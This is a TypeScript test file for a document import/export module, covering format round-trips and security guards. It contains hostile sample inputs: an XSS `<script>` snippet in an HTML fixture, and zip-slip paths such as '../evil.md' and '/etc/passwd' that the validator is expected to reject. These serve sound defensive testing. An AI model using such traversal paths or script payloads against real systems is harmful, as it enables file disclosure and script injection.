/**
 * Unit, round-trip, real-world fixture, and security tests for Docs Import & Export
 * (Lane IMPEX) — no database required.
 *
 * Covers:
 * - Isolated worker_threads execution (`runImportWorker`) under tsx
 * - Markdown export -> import round-trip (headings, inline marks, links, lists,
 *   checklists, tables, code blocks, quotes, callouts, toggles, images)
 * - Word (.docx) export (`buildDocxBuffer`) -> import (`mammoth`) round-trip
 *   including embedded PNG image, tables, lists, headings, links, code
 * - HTML import (full HTML document `<title>` extraction without leaking `<title>`
 *   into body, windows-1252 fallback)
 * - Realistic Notion `.zip` export (1-level nested `Export-<uuid>.zip` wrapper,
 *   parent page + sibling folder sub-pages, plain folders, embedded PNG/JPEG images,
 *   percent-encoded/Unicode filenames, internal `.md` link rewriting to `/d/<uuid>`,
 *   skipped `.csv` databases & `.pdf` attachments listed in import report)
 * - Malicious fixtures:
 *   - Zip-slip (`../`, absolute `/etc/passwd`, Windows drive `C:\`, NUL byte)
 *   - Symlink archive entries, encrypted entries, NFC/case-fold duplicate entries
 *   - Zip bombs (high ratio > 100:1, compound ratio across nested wrapper zip,
 *     entry count cap, uncompressed budget cap, spoofed header sizes)
 *   - `.docx` XXE / DTD (`<!DOCTYPE`, `<!ENTITY`, split across read chunks,
 *     UTF-16 BOM XML, OLE encrypted `.docx`, `vbaProject.bin` macro part stripped,
 *     external `r:link` image never read)
 *   - Hostile HTML & Markdown HTML blocks (`<script>`, `<iframe>`, `<svg onload>`,
 *     `<math>`, `<template>`, `onclick`, `javascript:` / `vbscript:` / `data:` URLs,
 *     remote `<img src="https://...">` stripped with zero remote fetch, forged
 *     `taskView` / `nativeMention` / `blockId`, `colspan="99999"`, 50-deep nesting,
 *     600 HTML-block DoS cap)
 *   - Raster image pixel-bomb rejection (> 16,384 px / > 50 MP)
 *   - Shared `impex-admission` concurrency gate (weighted processing + upload slots)
 *   - `splitDocumentToFit` splitting oversized documents under the Yjs byte cap
 */
import assert from 'node:assert/strict';
import { mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';
import { deflateRawSync } from 'node:zlib';
import { strToU8, unzipSync, zipSync } from 'fflate';
import { jsonToMarkdown, jsonToText } from '@deft/doc-schema';
import { buildDocxBuffer, DocxExportTooLargeError } from '../src/lib/document-export-docx.js';
import { expandExportJson } from '../src/lib/document-export.js';
import { DocumentRefusal } from '../src/lib/documents.js';
import {
  measureEncodedYjsBytes,
  SANITIZE_LIMITS,
  sanitizeImportedJson,
  sanitizeImportVersionName,
  sanitizeLinkHref,
  splitDocumentToFit,
  type JSONContent,
} from '../src/lib/document-import-sanitize.js';
import { executeImportWorkerTask } from '../src/lib/document-import-worker.js';
import { ImportWorkerError, runImportWorker } from '../src/lib/document-import-worker-runner.js';
import {
  _getImpexAdmissionStatsForTest,
  _resetImpexAdmissionForTest,
  acquireImpexProcessingSlot,
  acquireImpexUploadSlot,
  ImpexBusyError,
} from '../src/lib/impex-admission.js';
import {
  contentDispositionAttachment,
  inspectRasterImage,
  parseRasterDimensions,
  sanitizeXmlText,
} from '../src/lib/impex-image.js';
import {
  DOCX_ZIP_BUDGET,
  NOTION_ZIP_BUDGET,
  scanZipArchive,
  validateAndRepackageDocx,
  validateZipEntryPath,
  ZipSecurityError,
} from '../src/lib/impex-zip.js';

// ── Helpers ──────────────────────────────────────────────────────────────────

function crc32(buf: Uint8Array): number {
  let c = 0xffffffff;
  for (let i = 0; i < buf.length; i++) {
    c ^= buf[i]!;
    for (let k = 0; k < 8; k++) c = (c >>> 1) ^ (0xedb88320 & -(c & 1));
  }
  return (c ^ 0xffffffff) >>> 0;
}

/** Build a valid minimal RGB PNG with custom width/height. */
function makePng(width = 2, height = 2, validData = true): Buffer {
  function chunk(type: string, data: Buffer): Buffer {
    const typeBuf = Buffer.from(type, 'ascii');
    const len = Buffer.alloc(4);
    len.writeUInt32BE(data.length, 0);
    const crcInput = Buffer.concat([typeBuf, data]);
    const crcBuf = Buffer.alloc(4);
    crcBuf.writeUInt32BE(crc32(crcInput), 0);
    return Buffer.concat([len, typeBuf, data, crcBuf]);
  }
  const sig = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(width, 0);
  ihdr.writeUInt32BE(height, 4);
  ihdr[8] = 8; // bit depth
  ihdr[9] = 2; // RGB
  ihdr[10] = 0;
  ihdr[11] = 0;
  ihdr[12] = 0;
  const raw = validData ? Buffer.alloc(height * (1 + width * 3), 0x80) : Buffer.from([0]);
  const idat = Buffer.from([0x78, 0x01, ...deflateRawSync(raw), 0, 0, 0, 1]);
  return Buffer.concat([sig, chunk('IHDR', ihdr), chunk('IDAT', idat), chunk('IEND', Buffer.alloc(0))]);
}

/** Build a minimal JPEG header with SOF0 dimensions so inspectRasterImage accepts it. */
function makeJpeg(width = 4, height = 3): Buffer {
  return Buffer.from([
    0xff, 0xd8, // SOI
    0xff, 0xe0, 0x00, 0x10, // APP0
    0x4a, 0x46, 0x49, 0x46, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00,
    0xff, 0xc0, 0x00, 0x0b, 0x08, // SOF0
    (height >> 8) & 0xff, height & 0xff,
    (width >> 8) & 0xff, width & 0xff,
    0x01, 0x01, 0x11, 0x00,
    0xff, 0xd9, // EOI
  ]);
}

/**
 * Build a raw ZIP buffer with full control over flags, external attributes
 * (e.g. Unix symlink mode 0o120777), filenames (even raw `../` or NUL bytes),
 * and optionally spoofed uncompressed size headers.
 */
function buildRawZip(
  entries: Array<{
    name: string;
    data: Uint8Array;
    compress?: boolean;
    generalPurposeBitFlag?: number;
    versionMadeBy?: number;
    externalFileAttributes?: number;
    spoofUncompressedSize?: number;
  }>,
): Buffer {
  const localParts: Buffer[] = [];
  const centralParts: Buffer[] = [];
  let offset = 0;

  for (const entry of entries) {
    const nameBytes = Buffer.from(entry.name, 'utf8');
    const compressed = entry.compress ? deflateRawSync(entry.data) : Buffer.from(entry.data);
    const method = entry.compress ? 8 : 0;
    const crc = crc32(entry.data);
    const flags = entry.generalPurposeBitFlag ?? 0;
    const uncompressedSize = entry.spoofUncompressedSize ?? entry.data.length;

    const lfh = Buffer.alloc(30);
    lfh.writeUInt32LE(0x04034b50, 0);
    lfh.writeUInt16LE(20, 4);
    lfh.writeUInt16LE(flags, 6);
    lfh.writeUInt16LE(method, 8);
    lfh.writeUInt16LE(0, 10);
    lfh.writeUInt16LE(0, 12);
    lfh.writeUInt32LE(crc, 14);
    lfh.writeUInt32LE(compressed.length, 18);
    lfh.writeUInt32LE(uncompressedSize, 22);
    lfh.writeUInt16LE(nameBytes.length, 26);
    lfh.writeUInt16LE(0, 28);

    localParts.push(lfh, nameBytes, compressed);

    const cdh = Buffer.alloc(46);
    cdh.writeUInt32LE(0x02014b50, 0);
    cdh.writeUInt16LE(entry.versionMadeBy ?? ((3 << 8) | 20), 4); // Unix
    cdh.writeUInt16LE(20, 6);
    cdh.writeUInt16LE(flags, 8);
    cdh.writeUInt16LE(method, 10);
    cdh.writeUInt16LE(0, 12);
    cdh.writeUInt16LE(0, 14);
    cdh.writeUInt32LE(crc, 16);
    cdh.writeUInt32LE(compressed.length, 20);
    cdh.writeUInt32LE(uncompressedSize, 24);
    cdh.writeUInt16LE(nameBytes.length, 28);
    cdh.writeUInt16LE(0, 30);
    cdh.writeUInt16LE(0, 32);
    cdh.writeUInt16LE(0, 34);
    cdh.writeUInt16LE(0, 36);
    cdh.writeUInt32LE(entry.externalFileAttributes ?? 0, 38);
    cdh.writeUInt32LE(offset, 42);

    centralParts.push(cdh, nameBytes);
    offset += lfh.length + nameBytes.length + compressed.length;
  }

  const centralDir = Buffer.concat(centralParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(0, 4);
  eocd.writeUInt16LE(0, 6);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(centralDir.length, 12);
  eocd.writeUInt32LE(offset, 16);
  eocd.writeUInt16LE(0, 20);

  return Buffer.concat([...localParts, centralDir, eocd]);
}

async function withTempDir<T>(fn: (dir: string) => Promise<T>): Promise<T> {
  const dir = await mkdtemp(join(tmpdir(), 'deft-impex-unit-'));
  try {
    return await fn(dir);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
}

async function readDocJson(jsonPath: string): Promise<JSONContent> {
  return JSON.parse(await readFile(jsonPath, 'utf8')) as JSONContent;
}

function collectNodes(node: JSONContent, predicate: (n: JSONContent) => boolean, out: JSONContent[] = []): JSONContent[] {
  if (predicate(node)) out.push(node);
  if (Array.isArray(node.content)) {
    for (const child of node.content) collectNodes(child, predicate, out);
  }
  return out;
}

// ── 1. Worker isolation + Markdown round-trip ────────────────────────────────

test('Markdown export -> isolated worker_threads import round-trip preserves structure and marks', async () => {
  const originalDoc: JSONContent = {
    type: 'doc',
    content: [
      { type: 'heading', attrs: { level: 1 }, content: [{ type: 'text', text: 'Quarterly Roadmap' }] },
      { type: 'heading', attrs: { level: 2 }, content: [{ type: 'text', text: 'Milestones' }] },
      {
        type: 'paragraph',
        content: [
          { type: 'text', text: 'Normal ' },
          { type: 'text', text: 'bold', marks: [{ type: 'bold' }] },
          { type: 'text', text: ' and ' },
          { type: 'text', text: 'italic', marks: [{ type: 'italic' }] },
          { type: 'text', text: ' and ' },
          { type: 'text', text: 'struck', marks: [{ type: 'strike' }] },
          { type: 'text', text: ' and ' },
          { type: 'text', text: 'code()', marks: [{ type: 'code' }] },
          { type: 'text', text: ' with ' },
          { type: 'text', text: 'a link', marks: [{ type: 'link', attrs: { href: 'https://deft.example/docs' } }] },
        ],
      },
      {
        type: 'bulletList',
        content: [
          { type: 'listItem', content: [{ type: 'paragraph', content: [{ type: 'text', text: 'First bullet' }] }] },
          { type: 'listItem', content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Second bullet' }] }] },
        ],
      },
      {
        type: 'orderedList',
        content: [
          { type: 'listItem', content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Step one' }] }] },
          { type: 'listItem', content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Step two' }] }] },
        ],
      },
      {
        type: 'taskList',
        content: [
          { type: 'taskItem', attrs: { checked: true }, content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Shipped item' }] }] },
          { type: 'taskItem', attrs: { checked: false }, content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Open item' }] }] },
        ],
      },
      {
        type: 'blockquote',
        content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Important quote here.' }] }],
      },
      {
        type: 'codeBlock',
        attrs: { language: 'ts' },
        content: [{ type: 'text', text: 'const answer = 42;' }],
      },
      {
        type: 'table',
        content: [
          {
            type: 'tableRow',
            content: [
              { type: 'tableHeader', content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Area' }] }] },
              { type: 'tableHeader', content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Owner' }] }] },
            ],
          },
          {
            type: 'tableRow',
            content: [
              { type: 'tableCell', content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Docs' }] }] },
              { type: 'tableCell', content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Team A' }] }] },
            ],
          },
        ],
      },
      { type: 'horizontalRule' },
    ],
  };

  const md = jsonToMarkdown(originalDoc);
  assert.match(md, /# Quarterly Roadmap/);
  assert.match(md, /\*\*bold\*\*/);
  assert.match(md, /- \[x\] Shipped item/);
  assert.match(md, /\|\s*Area\s*\|\s*Owner\s*\|/);

  await withTempDir(async (dir) => {
    const srcPath = join(dir, 'roadmap.md');
    await writeFile(srcPath, md, 'utf8');

    // Run through the REAL worker_threads Worker to verify tsx worker loading!
    const plan = await runImportWorker({
      inputPath: srcPath,
      filename: 'roadmap.md',
      formatHint: 'markdown',
      tempDir: dir,
      compressedBytes: Buffer.byteLength(md, 'utf8'),
    });

    assert.equal(plan.format, 'markdown');
    assert.equal(plan.documents.length, 1);
    const imported = plan.documents[0]!;
    assert.equal(imported.title, 'Quarterly Roadmap');

    const doc = await readDocJson(imported.jsonPath);
    const text = jsonToText(doc);
    assert.match(text, /Milestones/);
    assert.match(text, /First bullet/);
    assert.match(text, /Step one/);
    assert.match(text, /Shipped item/);
    assert.match(text, /Important quote here\./);
    assert.match(text, /const answer = 42;/);
    assert.match(text, /Area/);
    assert.match(text, /Team A/);

    assert.ok(collectNodes(doc, (n) => n.type === 'heading').length >= 1);
    assert.ok(collectNodes(doc, (n) => n.type === 'bulletList').length >= 1);
    assert.ok(collectNodes(doc, (n) => n.type === 'orderedList').length >= 1);
    assert.ok(collectNodes(doc, (n) => n.type === 'taskList').length >= 1);
    assert.ok(collectNodes(doc, (n) => n.type === 'blockquote').length >= 1);
    assert.ok(collectNodes(doc, (n) => n.type === 'codeBlock').length >= 1);
    assert.ok(collectNodes(doc, (n) => n.type === 'table').length >= 1);
    assert.ok(collectNodes(doc, (n) => n.type === 'horizontalRule').length >= 1);

    const taskItems = collectNodes(doc, (n) => n.type === 'taskItem');
    assert.equal(taskItems.length, 2);
    assert.equal(taskItems[0]!.attrs?.checked, true);
    assert.equal(taskItems[1]!.attrs?.checked, false);

    const linkNodes = collectNodes(doc, (n) => n.type === 'text' && Array.isArray(n.marks) && n.marks.some((m) => m.type === 'link'));
    assert.equal(linkNodes.length, 1);
    const linkMark = linkNodes[0]!.marks!.find((m) => m.type === 'link');
    assert.equal(linkMark?.attrs?.href, 'https://deft.example/docs');
  });
});

// ── 2. Word (.docx) round-trip (buildDocxBuffer -> mammoth worker) ───────────

test('Word (.docx) export -> import round-trip preserves text, formatting, tables, lists, and embedded PNG image', async () => {
  const pngBytes = makePng(16, 12);
  const fileId = '00000000-0000-4000-8000-000000000099';

  const sourceDoc: JSONContent = {
    type: 'doc',
    content: [
      { type: 'heading', attrs: { level: 2 }, content: [{ type: 'text', text: 'Architecture Overview' }] },
      {
        type: 'paragraph',
        content: [
          { type: 'text', text: 'This spec has ' },
          { type: 'text', text: 'strong emphasis', marks: [{ type: 'bold' }] },
          { type: 'text', text: ' and ' },
          { type: 'text', text: 'a reference', marks: [{ type: 'link', attrs: { href: 'https://example.org/spec' } }] },
          { type: 'text', text: '.' },
        ],
      },
      {
        type: 'bulletList',
        content: [
          { type: 'listItem', content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Latency under 50ms' }] }] },
          { type: 'listItem', content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Zero data loss' }] }] },
        ],
      },
      {
        type: 'table',
        content: [
          {
            type: 'tableRow',
            content: [
              { type: 'tableHeader', content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Metric' }] }] },
              { type: 'tableHeader', content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Target' }] }] },
            ],
          },
          {
            type: 'tableRow',
            content: [
              { type: 'tableCell', content: [{ type: 'paragraph', content: [{ type: 'text', text: 'P99' }] }] },
              { type: 'tableCell', content: [{ type: 'paragraph', content: [{ type: 'text', text: '45ms' }] }] },
            ],
          },
        ],
      },
      {
        type: 'image',
        attrs: { fileId, alt: 'System diagram' },
      },
      {
        type: 'callout',
        attrs: { tone: 'info' },
        content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Heads up: rollout starts Monday.' }] }],
      },
    ],
  };

  const docxBuffer = await buildDocxBuffer({
    title: 'Design Spec Q4',
    content: sourceDoc,
    images: new Map([
      [fileId, { data: pngBytes, type: 'png', width: 16, height: 12 }],
    ]),
  });

  assert.ok(docxBuffer.length > 500, 'docx buffer is non-trivial');
  assert.equal(docxBuffer[0], 0x50); // P
  assert.equal(docxBuffer[1], 0x4b); // K

  await withTempDir(async (dir) => {
    const docxPath = join(dir, 'Design Spec Q4.docx');
    await writeFile(docxPath, docxBuffer);

    const plan = await executeImportWorkerTask({
      inputPath: docxPath,
      filename: 'Design Spec Q4.docx',
      formatHint: 'docx',
      tempDir: dir,
      compressedBytes: docxBuffer.length,
    });

    assert.equal(plan.format, 'docx');
    assert.equal(plan.documents.length, 1);
    assert.equal(plan.documents[0]!.title, 'Design Spec Q4');
    const doc = await readDocJson(plan.documents[0]!.jsonPath);
    const text = jsonToText(doc);

    assert.match(text, /Architecture Overview/);
    assert.match(text, /strong emphasis/);
    assert.match(text, /Latency under 50ms/);
    assert.match(text, /Zero data loss/);
    assert.match(text, /Metric/);
    assert.match(text, /45ms/);
    assert.match(text, /Heads up: rollout starts Monday\./);

    assert.ok(collectNodes(doc, (n) => n.type === 'table').length >= 1, 'table survived docx round-trip');
    assert.ok(collectNodes(doc, (n) => n.type === 'bulletList').length >= 1, 'bullet list survived docx round-trip');

    // Embedded PNG image should have been extracted into tempDir and linked via deft-import:<token>
    assert.equal(plan.images.length, 1, 'embedded PNG image extracted from .docx');
    const extracted = plan.images[0]!;
    assert.equal(extracted.mimeType, 'image/png');
    assert.equal(plan.documents[0]!.imageTokens.length, 1);
    assert.equal(plan.documents[0]!.imageTokens[0], extracted.token);
    const imgNodes = collectNodes(doc, (n) => n.type === 'image');
    assert.equal(imgNodes.length, 1);
    assert.equal(imgNodes[0]!.attrs?.fileId, `import:${extracted.token}`);
  });
});

test('DOCX export rejects newline-heavy code blocks before allocating unbounded TextRuns', async () => {
  const newlineFlood = '\n'.repeat(100_000);
  const floodDoc: JSONContent = {
    type: 'doc',
    content: [
      { type: 'codeBlock', attrs: { language: 'txt' }, content: [{ type: 'text', text: newlineFlood }] },
    ],
  };
  const started = Date.now();
  await assert.rejects(
    () => buildDocxBuffer({ title: 'Flood', content: floodDoc, images: new Map() }),
    (err: unknown) => err instanceof DocxExportTooLargeError && err.status === 413 && err.code === 'EXPORT_TOO_LARGE',
  );
  assert.ok(Date.now() - started < 1_000, 'newline flood rejected immediately without allocating runs');
});

test('export preparation rejects quadratic TOC expansion before allocating snapshot nodes', async () => {
  const headings: JSONContent[] = Array.from({ length: 500 }, (_, i) => ({
    type: 'heading',
    attrs: { level: 2 },
    content: [{ type: 'text', text: `Section ${i}` }],
  }));
  const tocs: JSONContent[] = Array.from({ length: 500 }, () => ({ type: 'tableOfContents' }));
  const doc: JSONContent = { type: 'doc', content: [...headings, ...tocs] };
  const started = Date.now();
  await assert.rejects(
    () =>
      expandExportJson(doc, {
        mentionLabels: new Map(),
        meetingHeader: [],
        readableFileIds: new Set(),
        resolveTaskView: async () => [],
      }),
    (err: unknown) => err instanceof DocumentRefusal && err.status === 413 && err.code === 'EXPORT_TOO_LARGE',
  );
  assert.ok(Date.now() - started < 1_000, 'quadratic TOC explosion refused before allocation');

  // TOC snapshots resolve nativeMention nodes in headings instead of leaking raw [[deft:kind:id]] tokens
  const mentionDoc: JSONContent = {
    type: 'doc',
    content: [
      { type: 'tableOfContents' },
      {
        type: 'heading',
        attrs: { level: 2 },
        content: [
          { type: 'text', text: 'Owner: ' },
          { type: 'nativeMention', attrs: { kind: 'person', id: '00000000-0000-4000-8000-000000000001' } },
          { type: 'text', text: ' & ' },
          { type: 'nativeMention', attrs: { kind: 'person', id: '00000000-0000-4000-8000-000000000002' } },
        ],
      },
    ],
  };
  const expanded = await expandExportJson(mentionDoc, {
    mentionLabels: new Map([['person:00000000-0000-4000-8000-000000000001', '@Mira']]),
    meetingHeader: [],
    readableFileIds: new Set(),
    resolveTaskView: async () => [],
  });
  const expandedStr = JSON.stringify(expanded);
  assert.doesNotMatch(expandedStr, /\[\[deft:/, 'no raw mention token leaked into TOC');
  assert.doesNotMatch(expandedStr, /00000000-0000-4000-8000-000000000002/, 'unavailable mention ID never leaked into TOC');
  assert.match(expandedStr, /Owner: @Mira & @someone/, 'TOC resolves visible and unavailable mentions cleanly');
});

test('DOCX export preserves orderedList start values and separates independent ordered lists', async () => {
  const doc: JSONContent = {
    type: 'doc',
    content: [
      {
        type: 'orderedList',
        attrs: { start: 1 },
        content: [
          { type: 'listItem', content: [{ type: 'paragraph', content: [{ type: 'text', text: 'First list item' }] }] },
        ],
      },
      { type: 'paragraph', content: [{ type: 'text', text: 'Break paragraph' }] },
      {
        type: 'orderedList',
        attrs: { start: 7 },
        content: [
          {
            type: 'listItem',
            content: [
              { type: 'paragraph', content: [{ type: 'text', text: 'Starts at seven' }] },
              {
                type: 'orderedList',
                attrs: { start: 3 },
                content: [
                  { type: 'listItem', content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Nested starts at three' }] }] },
                ],
              },
            ],
          },
        ],
      },
    ],
  };

  const buf = await buildDocxBuffer({ title: 'Lists', content: doc, images: new Map() });
  const parts = unzipSync(buf);
  const numberingXml = Buffer.from(parts['word/numbering.xml']!).toString('utf8');
  const documentXml = Buffer.from(parts['word/document.xml']!).toString('utf8');

  assert.match(numberingXml, /<w:start\s+w:val="7"\/>/, 'preserves start=7 on second ordered list');
  assert.match(numberingXml, /<w:start\s+w:val="3"\/>/, 'preserves start=3 on nested ordered list');
  const numIds = Array.from(documentXml.matchAll(/<w:numId\s+w:val="(\d+)"\/>/g)).map((m) => m[1]);
  assert.equal(new Set(numIds).size, 3, `expected 3 distinct numIds for 3 ordered lists, got ${JSON.stringify(numIds)}`);
});

// ── 3. HTML import (<title> extraction, full document, charset) ──────────────

test('HTML import extracts <title>, omits <title> from body, and decodes windows-1252', async () => {
  await withTempDir(async (dir) => {
    const html = `<!doctype html>
<html>
  <head>
    <meta charset="windows-1252">
    <title>Caf\xe9 Notes</title>
    <style>body { color: red; }</style>
    <script>alert('xss')</script>
  </head>
  <body>
    <h1>Welcome</h1>
    <p>Smart quotes \x93hello\x94 and <strong>bold</strong>.</p>
  </body>
</html>`;
    const buf = Buffer.from(html, 'latin1');
    const filePath = join(dir, 'cafe.html');
    await writeFile(filePath, buf);

    const plan = await executeImportWorkerTask({
      inputPath: filePath,
      filename: 'cafe.html',
      formatHint: 'html',
      tempDir: dir,
      compressedBytes: buf.length,
    });

    assert.equal(plan.format, 'html');
    assert.equal(plan.documents.length, 1);
    assert.equal(plan.documents[0]!.title, 'Café Notes');
    const bodyText = jsonToText(await readDocJson(plan.documents[0]!.jsonPath));
    assert.doesNotMatch(bodyText, /Café Notes/, '<title> must not leak into document body');
    assert.doesNotMatch(bodyText, /alert\('xss'\)/, 'script must be stripped');
    assert.doesNotMatch(bodyText, /color: red/, 'style must be stripped');
    assert.match(bodyText, /Welcome/);
    assert.match(bodyText, /“hello”/, 'windows-1252 curly quotes decoded');
  });
});

// ── 4. Realistic Notion .zip fixture (nested wrapper, hierarchy, links, skips)

test('Notion .zip fixture: 1-level nested wrapper, hierarchy, images, link rewriting, CSV & PDF skips', async () => {
  const pngBytes = makePng(8, 6);
  const jpgBytes = makeJpeg(10, 8);

  const innerZip = zipSync({
    'Product Handbook a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4.md': strToU8(
      `# Product Handbook\n\nSee [Onboarding Guide](Product%20Handbook%20a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4/Onboarding%20Guide%2011112222333344445555666677778888.md) and [External](https://example.com).\n\n![Logo](Product%20Handbook%20a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4/logo.png)\n`,
    ),
    'Product Handbook a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4/Onboarding Guide 11112222333344445555666677778888.md': strToU8(
      `# Onboarding Guide\n\nBack to [Handbook](../Product%20Handbook%20a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4.md).\n\n![Photo](team%20photo.jpg)\n`,
    ),
    'Product Handbook a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4/logo.png': pngBytes,
    'Product Handbook a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4/team photo.jpg': jpgBytes,
    'Engineering Notes/RFC 01 99998888777766665555444433332222.html': strToU8(
      `<html><head><title>RFC 01</title></head><body><h1>RFC 01</h1><p>Read the <a href="../Product%20Handbook%20a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4.md">Handbook</a>.</p></body></html>`,
    ),
    'Projects Database ffffeeeebbbbccccddddeeee11112222.csv': strToU8('Name,Status\nAlpha,Done\n'),
    'Product Handbook a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4/brochure.pdf': strToU8('%PDF-1.7\n'),
    '__MACOSX/._Product Handbook.md': strToU8('junk'),
  });

  const outerZip = zipSync({
    'Export-12345678-1234-4123-8123-123456789abc.zip': innerZip,
  });

  await withTempDir(async (dir) => {
    const zipPath = join(dir, 'notion-export.zip');
    await writeFile(zipPath, outerZip);

    const plan = await executeImportWorkerTask({
      inputPath: zipPath,
      filename: 'notion-export.zip',
      formatHint: 'notion_zip',
      tempDir: dir,
      compressedBytes: outerZip.length,
    });

    assert.equal(plan.format, 'notion_zip');
    assert.equal(plan.documents.length, 3, '3 pages imported (2 md + 1 html)');
    assert.equal(plan.folders.length, 1, '1 plain folder created (Engineering Notes)');
    assert.equal(plan.folders[0]!.name, 'Engineering Notes');

    const handbook = plan.documents.find((d) => d.title === 'Product Handbook');
    const onboarding = plan.documents.find((d) => d.title === 'Onboarding Guide');
    const rfc = plan.documents.find((d) => d.title === 'RFC 01');
    assert.ok(handbook && onboarding && rfc, 'all 3 pages found with Notion 32-hex IDs stripped');

    // Hierarchy: Onboarding Guide is a sub-page of Product Handbook
    assert.equal(onboarding.parentDocId, handbook.id);
    assert.equal(onboarding.folderKey, null);
    // RFC 01 lives inside the Engineering Notes plain folder
    assert.equal(rfc.parentDocId, null);
    assert.equal(rfc.folderKey, plan.folders[0]!.key);

    // Internal links rewritten to /d/<uuid>
    const handbookJson = await readDocJson(handbook.jsonPath);
    const handbookLinks = collectNodes(handbookJson, (n) =>
      n.type === 'text' && Array.isArray(n.marks) && n.marks.some((m) => m.type === 'link'),
    ).map((n) => n.marks!.find((m) => m.type === 'link')!.attrs?.href);
    assert.ok(handbookLinks.includes(`/d/${onboarding.id}`), `handbook links should rewrite to onboarding doc: ${JSON.stringify(handbookLinks)}`);
    assert.ok(handbookLinks.some((h) => h === 'https://example.com' || h === 'https://example.com/'), 'external link preserved');

    const onboardingJson = await readDocJson(onboarding.jsonPath);
    const onboardingLinks = collectNodes(onboardingJson, (n) =>
      n.type === 'text' && Array.isArray(n.marks) && n.marks.some((m) => m.type === 'link'),
    ).map((n) => n.marks!.find((m) => m.type === 'link')!.attrs?.href);
    assert.ok(onboardingLinks.includes(`/d/${handbook.id}`), 'relative ../ link rewritten');

    // Images attached to their owning pages
    assert.equal(handbook.imageTokens.length, 1);
    assert.equal(onboarding.imageTokens.length, 1);
    const imgByToken = new Map(plan.images.map((i) => [i.token, i]));
    assert.equal(imgByToken.get(handbook.imageTokens[0]!)?.mimeType, 'image/png');
    assert.equal(imgByToken.get(onboarding.imageTokens[0]!)?.mimeType, 'image/jpeg');

    // Report lists skipped CSV and PDF (and NOT __MACOSX)
    assert.ok(plan.report.skippedCsvs.some((p) => p.endsWith('.csv')), 'CSV database listed in skippedCsvs');
    assert.ok(plan.report.skippedOtherFiles.some((p) => p.endsWith('brochure.pdf')), 'PDF attachment listed in skippedOtherFiles');
    assert.ok(
      !plan.report.skippedOtherFiles.some((p) => p.includes('__MACOSX')) &&
      !plan.report.skippedCsvs.some((p) => p.includes('__MACOSX')),
      '__MACOSX ignored, not reported',
    );
  });
});

test('Notion outer wrapper ZIP > 10 MB (up to 50 MB) passes outer scan while ordinary entries stay capped at 10 MB', async () => {
  await withTempDir(async (dir) => {
    // Use small test budget (maxEntryBytes = 1 KiB, maxWrapperZipEntryBytes = 4 KiB)
    // to verify wrapper .zip allowance works without allocating 12 MB in memory.
    const wrapperPayload = Buffer.alloc(2048, 0x58);
    // Stored (level 0) so compression ratio is 1:1
    const outerWrapperZip = zipSync({ 'Export-11111111-1111-4111-8111-111111111111.zip': wrapperPayload }, { level: 0 });
    const wrapperPath = join(dir, 'outer-wrapper.zip');
    await writeFile(wrapperPath, outerWrapperZip);

    // Without wrapper allowance -> rejected as ARCHIVE_ENTRY_TOO_LARGE
    await assert.rejects(
      () => scanZipArchive(wrapperPath, { ...NOTION_ZIP_BUDGET, maxEntryBytes: 1024 }),
      (err: unknown) => err instanceof ZipSecurityError && err.code === 'ARCHIVE_ENTRY_TOO_LARGE',
    );
    // With wrapper allowance -> accepted
    const scanned = await scanZipArchive(wrapperPath, {
      ...NOTION_ZIP_BUDGET,
      maxEntryBytes: 1024,
      maxWrapperZipEntryBytes: 4096,
    });
    try {
      assert.equal(scanned.entries.length, 1);
      assert.equal(scanned.entries[0]!.actualBytes, 2048);
    } finally {
      scanned.zipfile.close();
    }
    // Ordinary non-zip entry > 1 KiB is still rejected even when maxWrapperZipEntryBytes is set
    const bigMdZip = zipSync({ 'page.md': wrapperPayload }, { level: 0 });
    const bigMdPath = join(dir, 'big-md.zip');
    await writeFile(bigMdPath, bigMdZip);
    await assert.rejects(
      () =>
        scanZipArchive(bigMdPath, {
          ...NOTION_ZIP_BUDGET,
          maxEntryBytes: 1024,
          maxWrapperZipEntryBytes: 4096,
        }),
      (err: unknown) => err instanceof ZipSecurityError && err.code === 'ARCHIVE_ENTRY_TOO_LARGE',
    );
  });
});

// ── 5. Malicious ZIP fixtures (zip-slip, symlinks, encrypted, duplicates, bombs)

test('ZIP path validator rejects traversal, absolute, Windows drive, and NUL paths', () => {
  for (const bad of ['../evil.md', 'a/../../evil.md', '/etc/passwd', 'C:\\Windows\\win.ini', 'ok\0.md', 'a\\..\\b.md']) {
    assert.throws(
      () => validateZipEntryPath(bad),
      (err: unknown) =>
        err instanceof ZipSecurityError && (err.code === 'PATH_TRAVERSAL' || err.code === 'INVALID_ARCHIVE_PATH'),
      `should reject ${bad}`,
    );
  }
